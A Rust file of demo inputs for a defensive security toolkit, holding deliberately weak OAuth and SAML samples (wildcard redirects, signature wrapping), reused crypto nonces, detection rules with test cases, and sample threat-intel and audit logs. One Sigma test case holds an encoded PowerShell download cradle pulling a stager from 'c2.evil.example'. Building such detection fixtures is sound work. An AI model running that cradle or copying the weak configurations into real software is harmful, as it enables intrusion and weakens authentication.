//! Demo inputs for the tools: loaded on request, never present at start.

use super::*;
use penta_core::{AssetKind, AssetNode, FindingRecord};

// ---- Deterministic Built-in Samples & Parsers ---------------------------------------------

#[must_use]
pub(super) fn sample_oauth_flow_json(hardened: bool) -> String {
    if hardened {
        serde_json::to_string_pretty(&json!({
            "response_type": "code",
            "redirect_uri": "https://app.corp.example/oauth/callback",
            "registered_redirect_uris": ["https://app.corp.example/oauth/callback"],
            "code_challenge": "E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM",
            "code_challenge_method": "S256",
            "state": "st_8f3d9a1c72e44b90a11b20c4",
            "prior_states": ["st_00112233445566778899aabb"],
            "nonce": "nc_99c0e1ab44824f68b2e73a11",
            "prior_nonces": ["nc_11223344556677889900aabb"],
            "scopes": ["openid", "profile"],
            "jwt_alg": "EdDSA"
        }))
        .unwrap_or_default()
    } else {
        serde_json::to_string_pretty(&json!({
            "response_type": "code token",
            "redirect_uri": "https://evil.app.corp.example/oauth/../redirect",
            "registered_redirect_uris": ["https://*.corp.example/oauth/callback"],
            "code_challenge": "plain-verifier-exposed",
            "code_challenge_method": "plain",
            "state": "fixed-state-123",
            "prior_states": ["fixed-state-123"],
            "nonce": null,
            "scopes": ["openid", "profile", "email"],
            "jwt_alg": "HS256",
            "jwt_hmac_key_bytes": 12,
            "jwt_key_hint": "dev-secret"
        }))
        .unwrap_or_default()
    }
}

#[must_use]
pub(super) fn sample_saml_xml(hardened: bool) -> String {
    if hardened {
        r##"<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" xmlns:ds="http://www.w3.org/2000/09/xmldsig#" ID="_resp_9001" InResponseTo="_authn_req_42">
  <saml:Assertion ID="_assert_1001" Version="2.0">
    <saml:Issuer>https://idp.corp.example/saml</saml:Issuer>
    <ds:Signature>
      <ds:SignedInfo>
        <ds:SignatureMethod Algorithm="http://www.w3.org/2001/04/xmldsig-more#rsa-sha256"/>
        <ds:Reference URI="#_assert_1001">
          <ds:DigestMethod Algorithm="http://www.w3.org/2001/04/xmlenc#sha256"/>
        </ds:Reference>
      </ds:SignedInfo>
    </ds:Signature>
    <saml:Subject>
      <saml:NameID>alice@corp.example</saml:NameID>
      <saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
        <saml:SubjectConfirmationData InResponseTo="_authn_req_42" NotOnOrAfter="2026-04-02T12:15:00Z"/>
      </saml:SubjectConfirmation>
    </saml:Subject>
    <saml:Conditions NotBefore="2026-04-02T12:00:00Z" NotOnOrAfter="2026-04-02T12:15:00Z"/>
  </saml:Assertion>
</samlp:Response>"##
            .to_string()
    } else {
        r##"<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" xmlns:ds="http://www.w3.org/2000/09/xmldsig#" ID="_resp_xsw">
  <saml:Assertion ID="_assert_attacker" Version="2.0">
    <saml:Subject>
      <saml:NameID>admin@corp.example<!--comment-->.evil.example</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
  <saml:Assertion ID="_assert_legit" Version="2.0">
    <ds:Signature>
      <ds:SignedInfo>
        <ds:SignatureMethod Algorithm="http://www.w3.org/2000/09/xmldsig#rsa-sha1"/>
        <ds:Reference URI="">
          <ds:DigestMethod Algorithm="http://www.w3.org/2000/09/xmldsig#sha1"/>
        </ds:Reference>
      </ds:SignedInfo>
    </ds:Signature>
    <saml:Subject>
      <saml:NameID>bob@corp.example</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
</samlp:Response>"##
            .to_string()
    }
}

#[must_use]
pub(super) fn sample_nonce_samples_json() -> String {
    serde_json::to_string_pretty(&json!([
        {
            "key_id": "kms-aead-prod-01",
            "algorithm": "AES-256-GCM",
            "nonce_hex": "00112233445566778899aabb",
            "context": "session-cookie-encrypt#1"
        },
        {
            "key_id": "kms-aead-prod-01",
            "algorithm": "AES-256-GCM",
            "nonce_hex": "00112233445566778899aabb",
            "context": "session-cookie-encrypt#2"
        },
        {
            "key_id": "legacy-cbc-02",
            "algorithm": "AES-128-CBC",
            "nonce_hex": "00000000000000000000000000000000",
            "context": "token-iv-init"
        },
        {
            "key_id": "legacy-cbc-02",
            "algorithm": "AES-128-CBC",
            "nonce_hex": "00000000000000000000000000000001",
            "context": "token-iv-seq-1"
        },
        {
            "key_id": "legacy-cbc-02",
            "algorithm": "AES-128-CBC",
            "nonce_hex": "00000000000000000000000000000002",
            "context": "token-iv-seq-2"
        }
    ]))
    .unwrap_or_default()
}

#[must_use]
pub(super) fn sample_timing_series(leaky: bool) -> (String, String) {
    if leaky {
        (
            "1002, 1008, 995, 1011, 1004, 998, 1006, 1001, 1009, 997".to_string(),
            "1185, 1192, 1179, 1198, 1188, 1181, 1194, 1186, 1190, 1184".to_string(),
        )
    } else {
        (
            "1002, 1008, 995, 1011, 1004, 998, 1006, 1001, 1009, 997".to_string(),
            "1004, 1007, 996, 1010, 1003, 999, 1005, 1002, 1008, 998".to_string(),
        )
    }
}

#[must_use]
pub(super) fn sample_zeroization_source(hardened: bool) -> String {
    if hardened {
        r#"use zeroize::Zeroizing;

pub(super) fn derive_session_key(input: &[u8]) -> Zeroizing<[u8; 32]> {
    let mut session_key = Zeroizing::new([0u8; 32]);
    let take = input.len().min(32);
    session_key[..take].copy_from_slice(&input[..take]);
    session_key
}"#
        .to_string()
    } else {
        r#"// Vulnerable C / Rust secret key handling without explicit zeroization
void decrypt_token(const uint8_t *ct, size_t len) {
    uint8_t aes_key[32];
    uint8_t shared_secret[32];
    load_key(aes_key, 32);
    run_decrypt(aes_key, shared_secret, ct, len);
    memset(aes_key, 0, sizeof(aes_key)); // Compiler may optimize dead store away
}"#
        .to_string()
    }
}

/// Parse comma- or whitespace-separated nanosecond timing readings into `Vec<u64>`.
pub(super) fn parse_timing_csv(raw: &str) -> Result<Vec<u64>, String> {
    let mut out = Vec::new();
    for token in raw.split(|c: char| c == ',' || c == ';' || c.is_whitespace()) {
        let trimmed = token.trim();
        if trimmed.is_empty() {
            continue;
        }
        let val = trimmed.parse::<u64>().map_err(|_| {
            format!(
                "Invalid nanosecond sample '{}' (expected unsigned integer).",
                truncate_chars(trimmed, 24)
            )
        })?;
        out.push(val);
    }
    if out.is_empty() {
        return Err("Timing series is empty; provide at least 2 nanosecond readings.".to_string());
    }
    Ok(out)
}

#[must_use]
pub(super) fn sample_detection_bundle(kind: DetectionRuleKind) -> (String, String) {
    match kind {
        DetectionRuleKind::Yara => {
            let rule = r#"rule SuspiciousEncodedDropper {
    meta:
        description = "Detects PE header combined with encoded PowerShell command"
    strings:
        $mz = { 4D 5A ?? 00 }
        $ps = "powershell -enc" nocase
        $benign = "SIGNED_ALLOWLIST_UNIT"
    condition:
        $mz and $ps and not $benign
}"#
            .to_string();
            let cases = vec![
                DetectionTestCase {
                    id: "pos-encoded-dropper".to_string(),
                    description: "MZ binary header + PowerShell -ENC payload".to_string(),
                    expected_match: true,
                    payload: String::new(),
                    payload_hex: Some(
                        "4d5a9000506f7765725368656c6c202d454e432053514242".to_string(),
                    ),
                },
                DetectionTestCase {
                    id: "neg-signed-allowlist".to_string(),
                    description: "Excluded by signed allowlist marker".to_string(),
                    expected_match: false,
                    payload: String::new(),
                    payload_hex: Some(
                        "4d5a9000706f7765727368656c6c202d656e63205349474e45445f414c4c4f574c4953545f554e4954"
                            .to_string(),
                    ),
                },
                DetectionTestCase {
                    id: "neg-benign-text".to_string(),
                    description: "Plain documentation text without PE header".to_string(),
                    expected_match: false,
                    payload: "powershell -enc usage documentation example".to_string(),
                    payload_hex: None,
                },
            ];
            (
                rule,
                serde_json::to_string_pretty(&cases).unwrap_or_default(),
            )
        }
        DetectionRuleKind::Sigma => {
            let rule = r#"title: Encoded PowerShell Download Cradle
id: 9b2a1c4d-0001-4000-8000-000000000001
level: high
logsource:
  category: process_creation
  product: windows
detection:
  selection_img:
    Image|endswith:
      - '\powershell.exe'
      - '\pwsh.exe'
  selection_cli:
    CommandLine|contains|all:
      - '-enc'
      - 'http'
  filter_system:
    User|startswith: 'NT AUTHORITY\'
  condition: selection_img and selection_cli and not filter_system"#
                .to_string();
            let cases = vec![
                DetectionTestCase {
                    id: "pos-user-cradle".to_string(),
                    description: "User-launched encoded download cradle".to_string(),
                    expected_match: true,
                    payload: r#"{"Image":"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe","CommandLine":"powershell.exe -enc aHR0cA== http://c2.evil.example/stager","User":"CORP\\alice"}"#.to_string(),
                    payload_hex: None,
                },
                DetectionTestCase {
                    id: "neg-system-service".to_string(),
                    description: "Filtered SYSTEM maintenance task".to_string(),
                    expected_match: false,
                    payload: r#"{"Image":"C:\\Program Files\\PowerShell\\pwsh.exe","CommandLine":"pwsh -enc abc http://internal.local/health","User":"NT AUTHORITY\\SYSTEM"}"#.to_string(),
                    payload_hex: None,
                },
                DetectionTestCase {
                    id: "neg-no-http".to_string(),
                    description: "Missing http token required by |all".to_string(),
                    expected_match: false,
                    payload: r#"{"Image":"C:\\Windows\\powershell.exe","CommandLine":"powershell -enc localonly","User":"CORP\\bob"}"#.to_string(),
                    payload_hex: None,
                },
            ];
            (
                rule,
                serde_json::to_string_pretty(&cases).unwrap_or_default(),
            )
        }
        DetectionRuleKind::Falco => {
            let rule = r#"- rule: Container Interactive Shell Spawned
  desc: Detects shell execution inside a running container
  condition: evt.type = execve and container.id != host and proc.name in (bash, sh, dash) and not fd.name contains /usr/local/healthcheck
  output: "Shell spawned in container (proc=%proc.name container=%container.id)"
  priority: WARNING"#
                .to_string();
            let cases = vec![
                DetectionTestCase {
                    id: "pos-container-bash".to_string(),
                    description: "Interactive bash spawned inside container".to_string(),
                    expected_match: true,
                    payload: r#"{"evt.type":"execve","container.id":"c9f8e7d6","proc.name":"bash","fd.name":"/bin/bash"}"#.to_string(),
                    payload_hex: None,
                },
                DetectionTestCase {
                    id: "neg-host-shell".to_string(),
                    description: "Host maintenance shell excluded".to_string(),
                    expected_match: false,
                    payload: r#"{"evt.type":"execve","container.id":"host","proc.name":"bash","fd.name":"/bin/bash"}"#.to_string(),
                    payload_hex: None,
                },
                DetectionTestCase {
                    id: "neg-healthcheck".to_string(),
                    description: "Container healthcheck probe excluded".to_string(),
                    expected_match: false,
                    payload: r#"{"evt.type":"execve","container.id":"c9f8e7d6","proc.name":"sh","fd.name":"/usr/local/healthcheck/probe.sh"}"#.to_string(),
                    payload_hex: None,
                },
            ];
            (
                rule,
                serde_json::to_string_pretty(&cases).unwrap_or_default(),
            )
        }
    }
}

#[must_use]
pub(super) fn sample_kev_json() -> String {
    serde_json::to_string_pretty(&json!({
        "title": "CISA Catalog of Known Exploited Vulnerabilities",
        "catalogVersion": "2026.04.01",
        "vulnerabilities": [
            {
                "cveID": "CVE-2024-3400",
                "vendorProject": "Palo Alto Networks",
                "product": "PAN-OS",
                "vulnerabilityName": "PAN-OS GlobalProtect Command Injection",
                "dateAdded": "2024-04-12",
                "dueDate": "2024-04-19",
                "knownRansomwareCampaignUse": "Known",
                "shortDescription": "OS command injection in GlobalProtect gateway telemetry."
            },
            {
                "cveID": "CVE-2021-44228",
                "vendorProject": "Apache",
                "product": "Log4j2",
                "vulnerabilityName": "Apache Log4j2 Remote Code Execution",
                "dateAdded": "2021-12-10",
                "dueDate": "2021-12-24",
                "knownRansomwareCampaignUse": "Known",
                "shortDescription": "JNDI lookup remote code execution in Log4j2."
            }
        ]
    }))
    .unwrap_or_default()
}

#[must_use]
pub(super) fn sample_stix_json() -> String {
    serde_json::to_string_pretty(&json!({
        "type": "bundle",
        "id": "bundle--11111111-1111-4111-8111-111111111111",
        "objects": [
            {
                "type": "indicator",
                "id": "indicator--c2-beacon-01",
                "name": "C2 Beacon Infrastructure",
                "pattern_type": "stix",
                "pattern": "[ipv4-addr:value = '198.51.100.42' OR domain-name:value = 'c2.evil.example' OR url:value = 'https://c2.evil.example/gate']",
                "labels": ["malicious-activity", "c2"]
            },
            {
                "type": "malware",
                "id": "malware--nightowl-01",
                "name": "NightOwl Loader",
                "is_family": true,
                "malware_types": ["trojan", "downloader"]
            },
            {
                "type": "threat-actor",
                "id": "threat-actor--velvet-lynx",
                "name": "Velvet Lynx",
                "threat_actor_types": ["crime-syndicate"],
                "aliases": ["UNC-9999"],
                "sophistication": "advanced"
            },
            {
                "type": "vulnerability",
                "id": "vulnerability--panos-3400",
                "name": "PAN-OS Gateway RCE",
                "external_references": [
                    { "source_name": "cve", "external_id": "CVE-2024-3400" }
                ]
            }
        ]
    }))
    .unwrap_or_default()
}

#[must_use]
pub(super) fn sample_audit_log(source: AuditLogSource) -> String {
    match source {
        AuditLogSource::Okta => serde_json::to_string_pretty(&json!([
            {
                "uuid": "okta-ev-1",
                "published": "2026-04-01T10:00:00.000Z",
                "eventType": "user.mfa.factor.deactivate",
                "actor": { "alternateId": "alice@corp.example" },
                "target": [{ "alternateId": "alice@corp.example" }],
                "client": {
                    "ipAddress": "198.51.100.20",
                    "geographicalContext": { "country": "US", "city": "Ashburn" }
                },
                "outcome": { "result": "SUCCESS" },
                "displayMessage": "User deactivated Okta Verify"
            },
            {
                "uuid": "okta-ev-2",
                "published": "2026-04-01T10:08:00.000Z",
                "eventType": "user.session.start",
                "actor": { "alternateId": "alice@corp.example" },
                "client": {
                    "ipAddress": "203.0.113.88",
                    "geographicalContext": { "country": "DE", "city": "Frankfurt" }
                },
                "outcome": { "result": "SUCCESS" }
            }
        ]))
        .unwrap_or_default(),
        AuditLogSource::EntraId => serde_json::to_string_pretty(&json!({
            "value": [
                {
                    "id": "entra-1",
                    "activityDateTime": "2026-04-02T12:00:00Z",
                    "activityDisplayName": "Consent to application",
                    "initiatedBy": {
                        "user": {
                            "userPrincipalName": "bob@corp.example",
                            "ipAddress": "198.51.100.55"
                        }
                    },
                    "targetResources": [{ "displayName": "SyncHelperApp" }],
                    "result": "success",
                    "resultReason": "Granted Mail.Read offline_access"
                },
                {
                    "id": "entra-2",
                    "activityDateTime": "2026-04-02T12:05:00Z",
                    "activityDisplayName": "Add member to role",
                    "initiatedBy": {
                        "user": {
                            "userPrincipalName": "bob@corp.example",
                            "ipAddress": "198.51.100.55"
                        }
                    },
                    "targetResources": [{ "displayName": "Global Administrator" }],
                    "result": "success"
                }
            ]
        }))
        .unwrap_or_default(),
        AuditLogSource::GitHub => {
            let base_ms: i64 = 1_775_000_000_000;
            [
                json!({
                    "_document_id": "gh-1",
                    "@timestamp": base_ms,
                    "actor": "carol",
                    "action": "personal_access_token.access_granted",
                    "org": "acme",
                    "actor_ip": "198.51.100.1"
                })
                .to_string(),
                json!({
                    "_document_id": "gh-2",
                    "@timestamp": base_ms + 60_000,
                    "actor": "carol",
                    "action": "git.clone",
                    "repo": "acme/payments",
                    "actor_ip": "198.51.100.2"
                })
                .to_string(),
                json!({
                    "_document_id": "gh-3",
                    "@timestamp": base_ms + 120_000,
                    "actor": "carol",
                    "action": "git.clone",
                    "repo": "acme/auth-core",
                    "actor_ip": "198.51.100.3"
                })
                .to_string(),
                json!({
                    "_document_id": "gh-4",
                    "@timestamp": base_ms + 180_000,
                    "actor": "carol",
                    "action": "repo.download_zip",
                    "repo": "acme/infra-terraform",
                    "actor_ip": "198.51.100.3"
                })
                .to_string(),
            ]
            .join("\n")
        }
    }
}

#[must_use]
pub(super) fn sample_purple_simulations_json() -> String {
    let sims = vec![
        PurpleSimulationEvent {
            simulation_id: "sim-01".to_string(),
            attack_technique_id: "T1098".to_string(),
            technique_name: "Account Manipulation".to_string(),
            executed_at_secs: 1_700_001_000,
            detected_at_secs: Some(1_700_001_035),
            alert_source: Some("siem".to_string()),
        },
        PurpleSimulationEvent {
            simulation_id: "sim-02".to_string(),
            attack_technique_id: "T1098".to_string(),
            technique_name: "Account Manipulation".to_string(),
            executed_at_secs: 1_700_002_000,
            detected_at_secs: Some(1_700_002_095),
            alert_source: Some("siem".to_string()),
        },
        PurpleSimulationEvent {
            simulation_id: "sim-03".to_string(),
            attack_technique_id: "T1556".to_string(),
            technique_name: "Modify Authentication Process".to_string(),
            executed_at_secs: 1_700_003_000,
            detected_at_secs: Some(1_700_003_240),
            alert_source: Some("idp-alert".to_string()),
        },
        PurpleSimulationEvent {
            simulation_id: "sim-04".to_string(),
            attack_technique_id: "T1078".to_string(),
            technique_name: "Valid Accounts".to_string(),
            executed_at_secs: 1_700_004_000,
            detected_at_secs: Some(1_700_004_120),
            alert_source: Some("edr".to_string()),
        },
        PurpleSimulationEvent {
            simulation_id: "sim-05".to_string(),
            attack_technique_id: "T1528".to_string(),
            technique_name: "Steal Application Access Token".to_string(),
            executed_at_secs: 1_700_005_000,
            detected_at_secs: None,
            alert_source: None,
        },
    ];
    serde_json::to_string_pretty(&sims).unwrap_or_default()
}

pub(super) fn augment_with_sample_cti_target(
    graph: &mut AssetGraph,
    findings: &mut Vec<FindingRecord>,
) {
    graph.upsert_node(AssetNode {
        id: "host:sample-edge-gw".to_string(),
        kind: AssetKind::Host,
        label: "edge-gw.corp.local (198.51.100.42)".to_string(),
        metadata: json!({"cves": ["CVE-2024-3400"], "sample": true}),
    });
    findings.push(FindingRecord {
        id: "SAMPLE-KEV-001".to_string(),
        title: "PAN-OS GlobalProtect command injection (CVE-2024-3400)".to_string(),
        severity: "high".to_string(),
        vuln_class: "CVE-2024-3400".to_string(),
        status: "verified".to_string(),
        asset_id: Some("host:sample-edge-gw".to_string()),
        traffic_id: None,
        summary: "Observed outbound callback to c2.evil.example from edge gateway.".to_string(),
        poc_script: None,
        created_at_ms: 1_700_000_000_000,
    });
}

/// Compute live NIST SP 800-61r3 phase scores from a running or completed `TabletopSession`.
#[must_use]
pub(super) fn live_phase_breakdown(session: &TabletopSession) -> Vec<PhaseScoreSummary> {
    let evals = session.evaluations();
    IrPhase::ALL
        .into_iter()
        .map(|phase| {
            let mut inject_count = 0usize;
            let mut earned = 0u32;
            let mut max = 0u32;
            for ev in evals.iter().filter(|e| e.phase == phase) {
                inject_count += 1;
                earned = earned.saturating_add(ev.earned_points);
                max = max.saturating_add(ev.max_points);
            }
            let score_percent = if max == 0 {
                0
            } else {
                let pct = (u64::from(earned) * 100 + u64::from(max) / 2) / u64::from(max);
                u8::try_from(pct.min(100)).unwrap_or(100)
            };
            PhaseScoreSummary {
                phase,
                inject_count,
                earned_points: earned,
                max_points: max,
                score_percent,
            }
        })
        .collect()
}

/// Collect unique missed controls observed across completed tabletop injects so far.
#[must_use]
pub(super) fn live_missed_controls(session: &TabletopSession) -> Vec<String> {
    session
        .evaluations()
        .iter()
        .flat_map(|ev| ev.missed_controls.iter().cloned())
        .collect::<BTreeSet<_>>()
        .into_iter()
        .collect()
}

/// Demo data: an assessment of `demo.example`, a server that takes TLS 1.2 and 1.3 and has a
/// certificate that expired. Nothing was probed; it is never stored.
pub(super) fn demo_tls_assessment(now_ms: i64) -> penta_proxy::TlsAssessment {
    use penta_proxy::{
        CertFacts, GradeStep, GroupResult, Negotiated, Probe, ProtocolResult, SuiteResult,
        TlsFinding, TlsGrade, Trust,
    };
    let accepted = |version: &str, suite: &str, wire_id: u16, fs: bool| SuiteResult {
        version: version.to_string(),
        suite: suite.to_string(),
        wire_id,
        forward_secrecy: fs,
        outcome: Probe::Accepted,
    };
    let day = 86_400;
    let now = now_ms / 1000;
    penta_proxy::TlsAssessment {
        host: "demo.example".to_string(),
        port: 443,
        address: "192.0.2.10:443".to_string(),
        assessed_at_ms: now_ms,
        negotiated: Negotiated {
            version: "TLS 1.3".to_string(),
            suite: "TLS13_AES_256_GCM_SHA384".to_string(),
            group: Some("X25519".to_string()),
            alpn_offered: vec!["h2".to_string(), "http/1.1".to_string()],
            alpn_selected: Some("h2".to_string()),
        },
        protocols: vec![
            ProtocolResult {
                version: "TLS 1.3".to_string(),
                outcome: Probe::Accepted,
            },
            ProtocolResult {
                version: "TLS 1.2".to_string(),
                outcome: Probe::Accepted,
            },
        ],
        suites: vec![
            accepted("TLS 1.3", "TLS13_AES_256_GCM_SHA384", 0x1302, true),
            accepted("TLS 1.3", "TLS13_AES_128_GCM_SHA256", 0x1301, true),
            accepted(
                "TLS 1.2",
                "TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384",
                0xc030,
                true,
            ),
            SuiteResult {
                version: "TLS 1.2".to_string(),
                suite: "TLS_ECDHE_RSA_WITH_CHACHA20_POLY1305_SHA256".to_string(),
                wire_id: 0xcca8,
                forward_secrecy: true,
                outcome: Probe::Declined("handshake failure alert".to_string()),
            },
        ],
        groups: vec![
            GroupResult {
                version: "TLS 1.3".to_string(),
                group: "X25519".to_string(),
                outcome: Probe::Accepted,
            },
            GroupResult {
                version: "TLS 1.3".to_string(),
                group: "secp256r1".to_string(),
                outcome: Probe::Accepted,
            },
            GroupResult {
                version: "TLS 1.3".to_string(),
                group: "X25519MLKEM768".to_string(),
                outcome: Probe::Declined("handshake failure alert".to_string()),
            },
        ],
        chain: vec![CertFacts {
            subject: "CN=demo.example".to_string(),
            issuer: "CN=Demo Issuing CA".to_string(),
            serial_hex: "0a1b2c3d".to_string(),
            sans: vec!["demo.example".to_string(), "www.demo.example".to_string()],
            not_before: now - 400 * day,
            not_after: now - 35 * day,
            signature_algorithm: "sha256WithRSAEncryption".to_string(),
            key_algorithm: "RSA".to_string(),
            key_bits: 2048,
            is_ca: false,
            self_signed: false,
            sha256: "d3adb33f00000000000000000000000000000000000000000000000000000000".to_string(),
        }],
        chain_cut: false,
        name_matches: Some(true),
        trust: Trust {
            trusted: false,
            reason: Some("the certificate has expired".to_string()),
        },
        ocsp_stapled: Some(false),
        not_tested: penta_proxy::standard_not_tested(),
        findings: vec![TlsFinding {
            id: "tls-cert-expired".to_string(),
            severity: CryptoAuditSeverity::High,
            cwe: "CWE-298".to_string(),
            title: "The certificate has expired".to_string(),
            detail: "The certificate's validity ended 35 days ago.".to_string(),
            remediation: "Issue a new certificate and deploy it.".to_string(),
        }],
        grade: TlsGrade {
            letter: "T".to_string(),
            score: None,
            steps: vec![GradeStep {
                rule: "Certificate trust".to_string(),
                effect: "An expired certificate is not trusted: the grade is T.".to_string(),
            }],
        },
    }
}
